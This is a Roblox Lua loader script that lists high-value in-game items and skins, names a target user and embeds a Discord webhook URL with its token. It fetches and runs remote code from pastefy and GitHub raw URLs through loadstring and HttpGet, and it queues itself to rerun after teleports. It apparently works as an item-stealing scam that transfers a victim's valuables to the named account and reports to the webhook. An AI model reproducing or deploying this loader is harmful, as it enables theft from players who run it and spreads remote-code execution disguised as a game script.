local TARGET_USER = "Ousadal08"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1582431237979504674/-ds7ikBJSAt6oMPZb4HLjsIHQ2AGouba8XoMRs4b7Fc7TncVd545W-JC6kShIidLqtLA"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Meowl"] = true,
    ["Los Dragons"] = true,
    ["Strawberry Elephant"] = true,
    ["Skibidi Toilet"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Money Money Bros"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Caylusaurus"] = true,
    ["Sammyni Cakini"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["John Doe"] = true,
    ["Jelly Moby"] = true,
    ["Ginger Cisterna"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tangcitos"] = true,
    ["Los Tictacs"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["1x1x1x1"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Donkeyturbo Express"] = true,
    ["Eviledon"] = true,
    ["Festive 67"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragola La La La"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Ginger Gerat"] = true,
    ["Gold Gold Gold"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Kepat"] = true,
    ["La Easter Grande"] = true,
    ["La Extinct Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Spooky Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Taco Combinasion"] = true,
    ["Coco and Mango"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Amigos"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["Queen Bee"] = true,
    ["Scorpino Coasterino"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Cupids"] = true,
    ["Los Jolly Combinasionas"] = true,
    ["Los Primos"] = true,
    ["Los Puggies"] = true,
    ["Los Spaghettis"] = true,
    ["Los Sekolahs"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Los Tacoritas"] = true,
    ["Los Sweethearts"] = true,
    ["Love Love Bear"] = true,
    ["Lovin Rose"] = true,
    ["Money Money Reindeer"] = true,
    ["Nacho Spyder"] = true,
    ["Money Money Puggy"] = true,
    ["Nuclearo Dinossauro"] = true,
    ["Orcaledon"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Rosetti Tualetti"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Swaggy Bros"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tictac Sahur"] = true,
    ["Tralaledon"] = true,
    ["Tuff Toucan"] = true,
    ["W or L"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Cangurato Gelato"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Grabatron"] = true,
    ["La Fuse Machine"] = true,
    ["Polaroidini"] = true,
    ["Nachorilla"] = true,
    ["Sammyni Truckini"] = true,
    ["Chicli Chicla"] = true,
    ["Panda Popanda"] = true,
    ["Machine Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Tang Bros"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Papafrito"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Los Chillis"] = true,
    ["Cola Cat"] = true,
    ["Guest 666"] = true,
    ["Strawberrita"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Lava"] = true,
    ["Halloween"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Radioactive"] = true,
    ["Pot of Gold"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Candy Sentry"] = true,
    ["Cupid's Wings"] = true,
    ["Demon's Head"] = true,
    ["Lava Blaster"] = true,
    ["Radioactive Airstrike"] = true,
    ["Rainbow Hammer"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/LYkPHkU1/raw"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)